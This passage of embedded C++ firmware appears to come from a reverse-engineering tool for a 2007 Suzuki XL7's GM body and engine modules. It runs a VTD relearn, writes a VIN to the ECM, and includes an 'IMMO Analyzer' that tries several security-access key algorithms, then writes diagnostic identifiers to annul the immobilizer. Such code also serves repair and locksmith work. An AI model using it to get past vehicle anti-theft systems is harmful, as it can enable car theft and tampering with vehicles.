    // ─── STEP 4: SecurityAccess — Send Key ──────────────────────────
    case VTD_SECURITY_KEY: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 4/10: SecurityAccess SendKey (algo %u/%u)", vtdAlgoIdx_, VTD_KEY_ALGO_COUNT);

        if (vtdTrySecurityAlgorithm(vtdSeedVal_, vtdAlgoIdx_)) {
            Serial.printf("[VTD] ★ Security UNLOCKED with algorithm %u ★\n", vtdAlgoIdx_);
            vtdStep_ = VTD_PROG_REQUEST;
        } else {
            vtdAlgoIdx_++;
            if (vtdAlgoIdx_ >= VTD_KEY_ALGO_COUNT) {
                Serial.println("[VTD] ✗ All key algorithms failed — continuing without security");
                vtdStep_ = VTD_PROG_REQUEST;
            } else {
                // Re-request seed (BCM may generate new seed after failed attempt)
                delay(200);
                feedWatchdog();
                uint8_t sub = GMLAN_SA_SPS_REQUEST_SEED;
                rLen = sizeof(resp);
                if (vtdGMLANSend(GMLAN_SID_SECURITY_ACCESS, &sub, 1, resp, rLen) &&
                    rLen >= 4 && resp[0] == (GMLAN_SID_SECURITY_ACCESS + 0x40)) {
                    vtdSeedVal_ = ((uint16_t)resp[2] << 8) | resp[3];
                    Serial.printf("[VTD] New seed=0x%04X\n", vtdSeedVal_);
                }
            }
        }
        break;
    }

    // ─── STEP 5: ProgrammingMode — RequestProgramming ───────────────
    case VTD_PROG_REQUEST: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 5/10: ProgrammingMode RequestProgramming");
        uint8_t sub = GMLAN_PM_REQUEST_PROG; // 0x01
        rLen = sizeof(resp);

        Serial.printf("[VTD] ProgrammingMode (0xA5 0x01) → 0x%03X ... ", vtdBcmTx_);

        if (vtdGMLANSend(GMLAN_SID_PROGRAMMING_MODE, &sub, 1, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_PROGRAMMING_MODE + 0x40)) {
            Serial.println("✓ RequestProgramming OK");
            vtdStep_ = VTD_PROG_ENABLE;
        } else {
            Serial.printf("✗ NRC=0x%02X — trying EnableProgramming directly\n",
                          (rLen >= 3) ? resp[2] : 0xFF);
            vtdStep_ = VTD_PROG_ENABLE;
        }
        break;
    }

    // ─── STEP 6: ProgrammingMode — EnableProgramming ────────────────
    case VTD_PROG_ENABLE: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 6/10: ProgrammingMode EnableProgramming");
        uint8_t sub = GMLAN_PM_ENABLE_PROG; // 0x03
        rLen = sizeof(resp);

        Serial.printf("[VTD] ProgrammingMode (0xA5 0x03) → 0x%03X ... ", vtdBcmTx_);

        if (vtdGMLANSend(GMLAN_SID_PROGRAMMING_MODE, &sub, 1, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_PROGRAMMING_MODE + 0x40)) {
            Serial.println("✓ EnableProgramming OK");
        } else {
            Serial.printf("✗ NRC=0x%02X — continuing\n",
                          (rLen >= 3) ? resp[2] : 0xFF);
        }
        vtdStep_ = VTD_START_LEARN;
        vtdStartLearnSub_ = 0;
        break;
    }

    // ─── STEP 7: Start VTD Learn ────────────────────────────────────
    case VTD_START_LEARN: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 7/10: Start VTD Learn (attempt %u)", vtdStartLearnSub_);

        bool started = false;
        rLen = sizeof(resp);

        switch (vtdStartLearnSub_) {
            case 0: {
                // Try DeviceControl (0xAE) with VTD learn payload
                // GM SPS typically uses DeviceControl to initiate VTD operations
                Serial.printf("[VTD] DeviceControl (0xAE) VTD Learn ... ");
                uint8_t dcPayload[] = { 0x01, 0x00 }; // Control type + data
                if (vtdGMLANSend(GMLAN_SID_DEVICE_CONTROL, dcPayload, 2, resp, rLen) &&
                    rLen >= 1 && resp[0] == (GMLAN_SID_DEVICE_CONTROL + 0x40)) {
                    Serial.println("✓ OK");
                    started = true;
                } else {
                    Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
                }
                break;
            }
            case 1: {
                // Try WriteDID (0x3B) to VTD-related DID
                Serial.printf("[VTD] WriteDID (0x3B) DID=0xB0 VTD Learn flag ... ");
                uint8_t wdPayload[] = { 0xB0, 0x01 }; // DID 0xB0, value 0x01 (learn)
                if (vtdGMLANSend(GMLAN_SID_WRITE_DID, wdPayload, 2, resp, rLen) &&
                    rLen >= 1 && resp[0] == (GMLAN_SID_WRITE_DID + 0x40)) {
                    Serial.println("✓ OK");
                    started = true;
                } else {
                    Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
                }
                break;
            }
            case 2: {
                // Try WriteDID to DID 0xA5 (ECU config)
                Serial.printf("[VTD] WriteDID (0x3B) DID=0xA5 config ... ");
                uint8_t wdPayload[] = { 0xA5, 0x01 };
                if (vtdGMLANSend(GMLAN_SID_WRITE_DID, wdPayload, 2, resp, rLen) &&
                    rLen >= 1 && resp[0] == (GMLAN_SID_WRITE_DID + 0x40)) {
                    Serial.println("✓ OK");
                    started = true;
                } else {
                    Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
                }
                break;
            }
            case 3: {
                // Try UDS RoutineControl if BCM supports it
                Serial.printf("[VTD] RoutineControl (0x31) StartRoutine 0x0001 ... ");
                uint8_t rcPayload[] = { 0x01, 0x00, 0x01 }; // StartRoutine, routineID=0x0001
                uint8_t rcReq[4] = { 0x31, 0x01, 0x00, 0x01 };
                rLen = sizeof(resp);
                vtdPauseTDM();
                if (gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, rcReq, 4, resp, rLen, 500) &&
                    rLen >= 1 && resp[0] == 0x71) {
                    Serial.println("✓ OK");
                    started = true;
                } else {
                    Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
                }
                vtdResumeTDM();
                break;
            }
            case 4: {
                // Try RoutineControl with FF01 (GM-specific)
                Serial.printf("[VTD] RoutineControl (0x31) StartRoutine 0xFF01 ... ");
                uint8_t rcReq[] = { 0x31, 0x01, 0xFF, 0x01 };
                rLen = sizeof(resp);
                vtdPauseTDM();
                if (gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, rcReq, 4, resp, rLen, 500) &&
                    rLen >= 1 && resp[0] == 0x71) {
                    Serial.println("✓ OK");
                    started = true;
                } else {
                    Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
                }
                vtdResumeTDM();
                break;
            }
            default: {
                // All attempts failed — start timer anyway (SPS might just need time)
                Serial.println("[VTD] ⚠ No learn command accepted — starting timer anyway");
                Serial.println("[VTD] The BCM may require the programming mode + 10min timer");
                started = true; // Force timer start
                break;
            }
        }

        if (started) {
            vtdTimerStart_ = millis();
            vtdLastTP_ = millis();
            vtdTPok_ = 0;
            vtdTPfail_ = 0;
            vtdStep_ = VTD_TIMER_ACTIVE;
            Serial.println("╔═══════════════════════════════════════════════════╗");
            Serial.println("║  VTD LEARN TIMER STARTED — 10 minutes            ║");
            Serial.println("║  Keep IGN ON, scan tool connected (us)           ║");
            Serial.println("║  TesterPresent every 2 seconds                   ║");
            Serial.println("╚═══════════════════════════════════════════════════╝");
        } else {
            vtdStartLearnSub_++;
            if (vtdStartLearnSub_ > 5) {
                vtdTimerStart_ = millis();
                vtdLastTP_ = millis();
                vtdTPok_ = 0;
                vtdTPfail_ = 0;
                vtdStep_ = VTD_TIMER_ACTIVE;
            }
        }
        break;
    }

    // ─── STEP 8: Timer Active — TesterPresent loop ──────────────────
    case VTD_TIMER_ACTIVE: {
        uint32_t elapsed = (now - vtdTimerStart_) / 1000;
        uint32_t remaining = (elapsed < VTD_TIMER_SECONDS) ? (VTD_TIMER_SECONDS - elapsed) : 0;

        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 8/10: Timer %u:%02u / %u:%02u",
                 (unsigned)(elapsed / 60), (unsigned)(elapsed % 60),
                 (unsigned)(VTD_TIMER_SECONDS / 60), (unsigned)(VTD_TIMER_SECONDS % 60));

        // Send TesterPresent every 2 seconds via DIRECT CAN (bypass IsoTP/UDS).
        // Old path: flushRx(50ms) + IsoTP send + receive(200ms) = ~265ms TDM pause.
        // New path: sendMessage(~15ms) + readLoop(~30ms) = ~45ms TDM pause.
        // BCM responds in 10-35ms when alive.
        if (now - vtdLastTP_ >= 2000) {
            vtdLastTP_ = now;
            bool tpOK = vtdDirectTP();
            if (tpOK) vtdTPok_++; else vtdTPfail_++;

            // Print progress every 10 seconds with TP statistics
            if (elapsed > 0 && elapsed % 10 == 0) {
                uint16_t total = vtdTPok_ + vtdTPfail_;
                Serial.printf("[VTD] Timer: %u:%02u / %u:%02u  TP=%s  (ok=%u fail=%u rate=%u%%)\n",
                              (unsigned)(elapsed / 60), (unsigned)(elapsed % 60),
                              (unsigned)(VTD_TIMER_SECONDS / 60), (unsigned)(VTD_TIMER_SECONDS % 60),
                              tpOK ? "OK" : "FAIL",
                              vtdTPok_, vtdTPfail_,
                              total > 0 ? (vtdTPok_ * 100 / total) : 0);
            }
            feedWatchdog();
        }

        // Check if timer completed
        if (elapsed >= VTD_TIMER_SECONDS) {
            Serial.printf("[VTD] ★ 10-MINUTE TIMER COMPLETE ★  TP stats: ok=%u fail=%u\n",
                          vtdTPok_, vtdTPfail_);
            vtdStep_ = VTD_RETURN_NORMAL;
        }
        break;
    }

    // ─── STEP 9: ReturnToNormal ─────────────────────────────────────
    case VTD_RETURN_NORMAL: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 9/10: ReturnToNormal");
        rLen = sizeof(resp);

        Serial.printf("[VTD] ReturnToNormal (0x20) → 0x%03X ... ", vtdBcmTx_);

        if (vtdGMLANSend(GMLAN_SID_RETURN_TO_NORMAL, nullptr, 0, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_RETURN_TO_NORMAL + 0x40)) {
            Serial.println("✓ OK");
        } else {
            Serial.printf("✗ NRC=0x%02X — continuing\n",
                          (rLen >= 3) ? resp[2] : 0xFF);
        }
        vtdStep_ = VTD_CLEAR_DTCS;
        break;
    }

    // ─── STEP 10: Clear DTCs ────────────────────────────────────────
    case VTD_CLEAR_DTCS: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Step 10/10: Clear DTCs");
        rLen = sizeof(resp);

        Serial.printf("[VTD] ClearDTC (0x04) → 0x%03X ... ", vtdBcmTx_);

        if (vtdGMLANSend(GMLAN_SID_CLEAR_DTC, nullptr, 0, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_CLEAR_DTC + 0x40)) {
            Serial.println("✓ DTCs cleared");
        } else {
            Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
        }
        vtdStep_ = VTD_COMPLETE;
        break;
    }

    // ─── COMPLETE ───────────────────────────────────────────────────
    case VTD_COMPLETE: {
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "VTD Learn COMPLETE — Turn OFF ignition, wait 2 min, then start");
        advancedOpState_ = OP_COMPLETE;
        Serial.println("╔═══════════════════════════════════════════════════════╗");
        Serial.println("║  VTD LEARN COMPLETE!                                 ║");
        Serial.println("║                                                      ║");
        Serial.println("║  Next steps:                                         ║");
        Serial.println("║  1. Turn OFF ignition                                ║");
        Serial.println("║  2. Wait 2 minutes                                   ║");
        Serial.println("║  3. Turn IGN to RUN for 15 seconds                   ║");
        Serial.println("║  4. Try to START the vehicle                         ║");
        Serial.println("║  5. Clear DTCs with scan tool                        ║");
        Serial.println("╚═══════════════════════════════════════════════════════╝");
        break;
    }

    case VTD_FAILED:
        advancedOpState_ = OP_ERROR;
        break;

    default:
        break;
    }

    feedWatchdog();
}

bool SuzukiReverseEngineering::startECMPairing(const char* vin) {
    if (!vin || strlen(vin) != 17) {
        lastError_ = "VIN must be 17 characters";
        return false;
    }
    strncpy(pairingVin_, vin, 17);
    pairingVin_[17] = '\0';
    advancedOpState_ = OP_ECM_PAIRING;
    advancedOpStep_ = 0;
    advancedOpLastMs_ = millis();
    snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM Pairing: Starting...");
    Serial.printf("[REVENG] ECM PAIRING INITIATED (VIN: %s)\n", vin);
    return true;
}

void SuzukiReverseEngineering::updateECMPairing() {
    uint32_t now = millis();
    if (now - advancedOpLastMs_ < 500) return;
    advancedOpLastMs_ = now;
    
    UDSClient* uds = hsUds_; // ECM pairing via CANHS
    if (!uds) { advancedOpState_ = OP_ERROR; return; }
    
    switch (advancedOpStep_) {
        case 0: // Extended session
            configureUDS(uds, 0x7E0, 0x7E8, 5000);
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM: Extended Session...");
            if (uds->diagnosticSessionControl(0x03)) {
                advancedOpStep_ = 1;
            } else {
                snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM: ExtSession FAILED NRC 0x%02X", uds->getLastNRC());
                advancedOpState_ = OP_ERROR;
            }
            break;

        case 1: // Disable DTCs
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM: Disable DTCs...");
            uds->controlDTCSetting(false); // Best effort
            advancedOpStep_ = 2;
            break;

        case 2: // Programming session
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM: Programming Session...");
            if (uds->diagnosticSessionControl(0x02)) {
                advancedOpStep_ = 3;
            } else {
                // Try continuing in ExtSession
                Serial.printf("[ECM-PAIR] ProgSession NRC 0x%02X — skip\n", uds->getLastNRC());
                uds->diagnosticSessionControl(0x03);
                advancedOpStep_ = 3;
            }
            break;

        case 3: // Security unlock (adaptive)
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM: Security Unlock...");
            unlockSecurityAdaptive();
            advancedOpStep_ = 4;
            break;

        case 4: { // Write VIN
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM: Writing VIN...");
            bool ok = uds->writeDataByIdentifier(0xF190, (const uint8_t*)pairingVin_, 17);
            if (ok) {
                Serial.printf("[ECM-PAIR] ✓ VIN written to ECM: %.17s\n", pairingVin_);
                advancedOpStep_ = 5;
            } else {
                snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM: WriteDID FAILED NRC 0x%02X", uds->getLastNRC());
                Serial.printf("[ECM-PAIR] ❌ WriteDID NRC 0x%02X\n", uds->getLastNRC());
                advancedOpState_ = OP_ERROR;
            }
            break;
        }

        case 5: { // Verify readback
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM: Verifying VIN...");
            uint8_t buf[32]; uint8_t len = sizeof(buf);
            if (uds->readDataByIdentifier(0xF190, buf, &len) && len >= 17 && memcmp(buf, pairingVin_, 17) == 0) {
                Serial.println("[ECM-PAIR] ✓ VIN verified!");
                advancedOpStep_ = 6;
            } else {
                Serial.println("[ECM-PAIR] ⚠ VIN verify failed — continuing");
                advancedOpStep_ = 6;
            }
            break;
        }

        case 6: // Cleanup
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "ECM Pairing COMPLETE ✓");
            uds->controlDTCSetting(true);
            uds->diagnosticSessionControl(0x01);
            advancedOpState_ = OP_COMPLETE;
            break;
    }
    feedWatchdog();
}

bool SuzukiReverseEngineering::startBCMConfiguration(const uint8_t* config_data, uint8_t config_len) {
    advancedOpState_ = OP_BCM_CONFIG;
    advancedOpStep_ = 0;
    advancedOpLastMs_ = millis();
    snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "BCM Config: Starting...");
    Serial.println("[REVENG] BCM CONFIGURATION INITIATED");
    return true;
}

void SuzukiReverseEngineering::updateBCMConfig() {
    uint32_t now = millis();
    if (now - advancedOpLastMs_ < 500) return;
    advancedOpLastMs_ = now;
    
    const uint32_t txId = 0x241, rxId = 0x641;

    switch (advancedOpStep_) {
        case 0:
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "BCM: InitDiagOp...");
            gmlanInitiateDiagOp(0x02, txId, rxId);
            advancedOpStep_ = 1;
            break;
        case 1:
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "BCM: DisableNormalComm...");
            gmlanDisableNormalComm(txId, rxId);
            advancedOpStep_ = 2;
            break;
        case 2:
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "BCM: Security Unlock...");
            gmlanUnlockSecurityFull(txId, rxId);
            advancedOpStep_ = 3;
            break;
        case 3:
            snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "BCM Config: COMPLETE ✓");
            advancedOpState_ = OP_COMPLETE;
            gmlanReturnToNormal(txId, rxId);
            break;
    }
    feedWatchdog();
}

bool SuzukiReverseEngineering::writeCodingData(uint16_t coding_did, const uint8_t* data, uint8_t len, bool use_canhs) {
    return writeDID(coding_did, data, len, use_canhs);
}

const char* SuzukiReverseEngineering::getAdvancedOpStatus() const {
    return advancedOpStatus_;
}

// ═══════════════════════════════════════════════════════════════════════
//  VIN / SERIAL EXTRACTION FROM SWCAN BROADCASTS
// ═══════════════════════════════════════════════════════════════════════
//  GM SWCAN broadcast frames con 29-bit IDs transportan datos del BCM
//  incluyendo fragmentos de VIN/serial en texto ASCII.
//  Frames observados en XL7 2007:
//    0x10024040 = "S3DA7178" (BCM serial part 1)
//    0x10026040 = "96100730" (BCM serial part 2)
//  El VIN completo (17 chars) puede venir en 3 fragmentos de 6+6+5 bytes
//  o vía lectura diagnóstica DID 0x90.
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::feedBroadcastFrame(uint32_t id, const uint8_t* data, uint8_t len) {
    if (len < 4) return;
    lastBroadcastMs_ = millis();

    // ── Check for ASCII content (VIN / serial fragments) ──
    uint8_t asciiCount = 0;
    for (uint8_t i = 0; i < len; i++) {
        if (data[i] >= 0x20 && data[i] <= 0x7E) asciiCount++;
    }

    // Frame es mayormente ASCII (≥6 de 8 bytes)
    if (asciiCount >= 6 && len >= 6) {
        // ── GM SWCAN broadcast IDs con datos BCM ──
        // 0x10024040 = BCM periodic (serial part 1)
        // 0x10026040 = BCM extended status (serial part 2)
        // 0x10028040 = IPC (puede tener VIN)
        // 0x100C4040 = BCM2 Extended Status

        switch (id) {
            case 0x10024040: // BCM serial fragment 1
                memcpy(vinFragment1_, data, len);
                vinFrag1Ok_ = true;
                break;
            case 0x10026040: // BCM serial fragment 2
                memcpy(vinFragment2_, data, len);
                vinFrag2Ok_ = true;
                break;
            case 0x10028040: // IPC — puede tener VIN fragment
            case 0x100C4040: // BCM2
                memcpy(vinFragment3_, data, len);
                vinFrag3Ok_ = true;
                break;
            default: break;
        }

        // ── Reconstruir serial del BCM (2 fragmentos = 16 chars) ──
        if (vinFrag1Ok_ && vinFrag2Ok_ && broadcastSerialLen_ == 0) {
            uint8_t pos = 0;
            for (uint8_t i = 0; i < 8 && pos < 19; i++) {
                if (vinFragment1_[i] >= 0x20 && vinFragment1_[i] <= 0x7E)
                    broadcastSerial_[pos++] = (char)vinFragment1_[i];
            }
            for (uint8_t i = 0; i < 8 && pos < 19; i++) {
                if (vinFragment2_[i] >= 0x20 && vinFragment2_[i] <= 0x7E)
                    broadcastSerial_[pos++] = (char)vinFragment2_[i];
            }
            broadcastSerial_[pos] = '\0';
            broadcastSerialLen_ = pos;

            Serial.printf("[VIN-BC] ★ BCM Serial extraído de broadcasts: %s\n", broadcastSerial_);
        }
    }

    // ── Buscar patrón VIN GM (empieza con dígito o letra, 17 chars en multiples frames) ──
    // El VIN GM para XL7 2007 empieza con "2S3D..." (USA) o "JS3T..." (Japan)
    // Algunos BCM broadcast el VIN en DIDs específicos o en frames extendidos
    if (id >= 0x04E0 && id <= 0x04EF && len == 8) {
        // Standard GMLAN VIN broadcast (arbitration IDs 0x4E0-0x4EF)
        // Formato: primer byte = fragment index (0-2), siguientes 6 bytes = VIN chars
        uint8_t fragIdx = data[0] & 0x07;
        if (fragIdx <= 2) {
            uint8_t offset = fragIdx * 6;
            for (uint8_t i = 1; i < len && (offset + i - 1) < 17; i++) {
                if (data[i] >= 0x30 && data[i] <= 0x5A) { // 0-9, A-Z
                    broadcastVin_[offset + i - 1] = (char)data[i];
                }
            }
            // Check si VIN completo (17 chars printables)
            uint8_t vinChars = 0;
            for (uint8_t i = 0; i < 17; i++) {
                if (broadcastVin_[i] >= '0' && broadcastVin_[i] <= 'Z') vinChars++;
            }
            if (vinChars >= 15 && broadcastVinLen_ == 0) {
                broadcastVin_[17] = '\0';
                broadcastVinLen_ = 17;
                Serial.printf("[VIN-BC] ★ VIN extraído de broadcast: %s\n", broadcastVin_);
            }
        }
    }
}

String SuzukiReverseEngineering::buildBroadcastInfoJSON() const {
    StaticJsonDocument<512> doc;
    doc["type"] = "broadcast_info";
    doc["serial"] = broadcastSerial_;
    doc["serialLen"] = broadcastSerialLen_;
    doc["vin"] = broadcastVin_;
    doc["vinLen"] = broadcastVinLen_;
    doc["frag1"] = vinFrag1Ok_;
    doc["frag2"] = vinFrag2Ok_;
    doc["frag3"] = vinFrag3Ok_;
    if (vinFrag1Ok_) {
        char hex[24] = "";
        for (uint8_t i = 0; i < 8; i++) { char t[4]; sprintf(t, "%02X", vinFragment1_[i]); strcat(hex, t); }
        doc["frag1Hex"] = hex;
        char asc[9] = "";
        for (uint8_t i = 0; i < 8; i++) asc[i] = (vinFragment1_[i] >= 0x20 && vinFragment1_[i] <= 0x7E) ? vinFragment1_[i] : '.';
        asc[8] = 0;
        doc["frag1Ascii"] = asc;
    }
    if (vinFrag2Ok_) {
        char hex[24] = "";
        for (uint8_t i = 0; i < 8; i++) { char t[4]; sprintf(t, "%02X", vinFragment2_[i]); strcat(hex, t); }
        doc["frag2Hex"] = hex;
        char asc[9] = "";
        for (uint8_t i = 0; i < 8; i++) asc[i] = (vinFragment2_[i] >= 0x20 && vinFragment2_[i] <= 0x7E) ? vinFragment2_[i] : '.';
        asc[8] = 0;
        doc["frag2Ascii"] = asc;
    }
    doc["lastMs"] = lastBroadcastMs_;
    char buf[512];
    serializeJson(doc, buf);
    return String(buf);
}

// ═══════════════════════════════════════════════════════════════════════
//  IMMO ANALYZER — Análisis completo + Anulación del Inmovilizador
// ═══════════════════════════════════════════════════════════════════════
//  Procedimiento integral de 11 fases:
//    1. Probe BCM (0x241/0x641)
//    2. InitDiagOp (sesión Programming/Extended)
//    3. DisableNormalComm (silenciar broadcasts)
//    4. SNAPSHOT ANTES: Leer TODOS los DIDs VTD/IMMO (0x90-0xDF)
//    5. SecurityAccess (SPS + DevCtrl, multi-algoritmo)
//    6. WriteDID — intentar anular VTD en cada DID encontrado
//    7. DeviceControl — intentar desactivar CPIDs VTD
//    8. SNAPSHOT DESPUÉS: Re-leer mismos DIDs
//    9. COMPARAR: Reportar EXACTAMENTE qué bytes cambiaron
//   10. ClearDTCs
//   11. ReturnToNormal
//
//  El reporte JSON incluye: before[]/after[]/changes[]/writeLog[]
//  permitiendo identificar con precisión los bits del inmovilizador.
// ═══════════════════════════════════════════════════════════════════════

// DIDs a escanear — cubre TODO lo relevante a VTD/IMMO/Config del BCM
const uint8_t SuzukiReverseEngineering::IMMO_DIDS[] = {
    0x90,  // VIN
    0x97,  // SystemName/EngineType
    0x99,  // ProgrammingDate
    0x9A,  // DiagnosticDataIdentifier
    0xA0,  // MEC (MfgEnableCounter)
    0xA1, 0xA2, 0xA3, 0xA4, 0xA5, 0xA6, 0xA7, 0xA8,  // ECU Config 1-8
    0xB0,  // ECU DiagnosticAddress
    0xB1,  // FuncSystems & VirtualDevs
    0xB2,  // GM ManufacturingData
    0xB5,  // GM BroadcastCode
    0xB6,  // GM TargetVehicle
    0xC0,  // BootSoftwarePartNumber
    0xC1, 0xC2, 0xC3,  // SoftwareModules
    0xCB,  // EndModelPartNumber
    0xDE,  // GMLANIdentificationData
    0xDF,  // ECU OdometerValue
};
const uint8_t SuzukiReverseEngineering::IMMO_DID_COUNT = sizeof(IMMO_DIDS);

bool SuzukiReverseEngineering::startImmoAnalyzer() {
    if (advancedOpState_ != OP_IDLE && advancedOpState_ != OP_COMPLETE && advancedOpState_ != OP_ERROR) {
        lastError_ = "Otra operación activa";
        return false;
    }
    immoStep_           = IMMO_PROBE_BCM;
    immoLastMs_         = 0;
    immoRetry_          = 0;
    immoDidIdx_         = 0;
    immoWriteIdx_       = 0;
    immoSecurityOk_     = false;
    immoBeforeCount_    = 0;
    immoAfterCount_     = 0;
    immoWriteLogCount_  = 0;
    immoFoundCount_     = 0;
    immoSweepIdx_       = 0;
    memset(immoFoundDIDs_, 0, sizeof(immoFoundDIDs_));
    memset(immoBefore_,  0, sizeof(immoBefore_));
    memset(immoAfter_,   0, sizeof(immoAfter_));
    memset(immoWriteLog_,0, sizeof(immoWriteLog_));
    strcpy(immoStatus_, "Iniciando IMMO Analyzer...");
    advancedOpState_ = OP_IMMO_ANALYZER;

    Serial.println("╔══════════════════════════════════════════════════════╗");
    Serial.println("║    IMMO ANALYZER — Análisis + Anulación IMMO        ║");
    Serial.println("║  Lectura completa DIDs → Security → Write → Verify  ║");
    Serial.println("╚══════════════════════════════════════════════════════╝");
    return true;
}

void SuzukiReverseEngineering::stopImmoAnalyzer() {
    if (immoStep_ > IMMO_IDLE && immoStep_ < IMMO_COMPLETE) {
        // Intentar ReturnToNormal antes de abortar
        gmlanReturnToNormal(0x241, 0x641);
    }
    immoStep_ = IMMO_IDLE;
    if (advancedOpState_ == OP_IMMO_ANALYZER) advancedOpState_ = OP_IDLE;
    Serial.println("[IMMO] Analyzer detenido");
}

void SuzukiReverseEngineering::updateImmoAnalyzer() {
    if (immoStep_ == IMMO_IDLE || immoStep_ >= IMMO_COMPLETE) return;

    uint32_t now = millis();
    if (now - immoLastMs_ < 350) return;  // throttle 350ms entre pasos
    immoLastMs_ = now;

    uint8_t resp[64]; uint16_t rLen;
    bool ok;

    switch (immoStep_) {

    // ── FASE 1: Probe BCM ──────────────────────────────────────────────
    case IMMO_PROBE_BCM: {
        strcpy(immoStatus_, "Probe BCM 0x241/0x641...");
        Serial.println("[IMMO] ▶ Fase 1: Probe BCM");
        ok = gmlanTesterPresent(0x241, 0x641);
        if (ok) {
            Serial.println("[IMMO] ✓ BCM responde en 0x241/0x641");
            immoRetry_ = 0;
            immoStep_ = IMMO_INIT_DIAG;
        } else {
            if (++immoRetry_ > 4) {
                strcpy(immoStatus_, "BCM no responde después de 5 intentos");
                Serial.println("[IMMO] ✗ BCM no responde — FAILED");
                immoStep_ = IMMO_FAILED;
            }
        }
        break;
    }

    // ── FASE 2: Init Diagnostic ────────────────────────────────────────
    case IMMO_INIT_DIAG: {
        strcpy(immoStatus_, "InitDiagOp Programming...");
        Serial.println("[IMMO] ▶ Fase 2: InitDiagOp");
        ok = gmlanInitiateDiagOp(0x02, 0x241, 0x641);
        if (ok) {
            Serial.println("[IMMO] ✓ Sesión Programming activa");
            immoStep_ = IMMO_DISABLE_COMM;
        } else {
            ok = gmlanInitiateDiagOp(0x03, 0x241, 0x641);
            if (ok) {
                Serial.println("[IMMO] ✓ Sesión Extended activa");
                immoStep_ = IMMO_DISABLE_COMM;
            } else {
                Serial.println("[IMMO] ⚠ InitDiagOp rechazado — continuando sin sesión");
                immoStep_ = IMMO_DISABLE_COMM;
            }
        }
        immoRetry_ = 0;
        break;
    }

    // ── FASE 3: Disable Normal Comm ────────────────────────────────────
    case IMMO_DISABLE_COMM: {
        strcpy(immoStatus_, "DisableNormalComm (silenciar bus)...");
        Serial.println("[IMMO] ▶ Fase 3: DisableNormalComm");
        ok = gmlanDisableNormalComm(0x241, 0x641);
        Serial.printf("[IMMO] DisableNormalComm: %s\n", ok ? "OK ✓" : "rechazado (no crítico)");
        immoSweepIdx_ = 0;
        immoFoundCount_ = 0;
        memset(immoFoundDIDs_, 0, sizeof(immoFoundDIDs_));
        immoStep_ = IMMO_DID_SWEEP;
        break;
    }

    // ── FASE 3b: DID Sweep 0x00-0xFF ───────────────────────────────────
    case IMMO_DID_SWEEP: {
        // Sweep 8 DIDs per iteration — 200ms timeout (~7s total for 256 DIDs)
        const uint8_t BATCH = 8;
        uint8_t consecTimeouts = 0;  // track consecutive timeouts for wake-up

        for (uint8_t b = 0; b < BATCH && immoSweepIdx_ < 256; b++, immoSweepIdx_++) {
            uint8_t did = (uint8_t)immoSweepIdx_;

            // TesterPresent + TDM re-wake every 8 DIDs
            if (immoSweepIdx_ > 0 && (immoSweepIdx_ % 8) == 0) {
                injectTDM641Template();
                delay(30);
                if (!gmlanTesterPresent(0x241, 0x641)) {
                    delay(50);
                    gmlanTesterPresent(0x241, 0x641);
                }
                consecTimeouts = 0;
            }

            // If 2+ consecutive timeouts → BCM asleep, wake it up first
            if (consecTimeouts >= 2) {
                Serial.printf("[IMMO] SWEEP: %u timeouts → re-wake BCM\n", consecTimeouts);
                injectTDM641Template();
                delay(50);
                gmlanTesterPresent(0x241, 0x641);
                consecTimeouts = 0;
            }

            snprintf(immoStatus_, sizeof(immoStatus_),
                     "DID Sweep: 0x%02X (%u/256) — %u encontrados",
                     did, immoSweepIdx_+1, immoFoundCount_);

            // Use gmlanSendRaw directly to distinguish NRC (awake) vs timeout (asleep)
            uint8_t req[2] = { 0x1A, did };
            uint8_t resp[64]; uint16_t rLen = sizeof(resp);
            bool gotResp = gmlanSendRaw(0x241, 0x641, req, 2, resp, rLen, 200);

            if (gotResp && rLen >= 3 && resp[0] == 0x5A && immoFoundCount_ < IMMO_MAX_DIDS) {
                // Positive response — DID is supported
                immoFoundDIDs_[immoFoundCount_++] = did;
                Serial.printf("[IMMO] ★ SWEEP: DID 0x%02X respondió (%u bytes)\n", did, rLen - 2);
                consecTimeouts = 0;
            } else if (rLen > 0) {
                // NRC or other response — BCM is awake, DID not supported
                consecTimeouts = 0;
            } else {
                // True timeout — BCM may be asleep
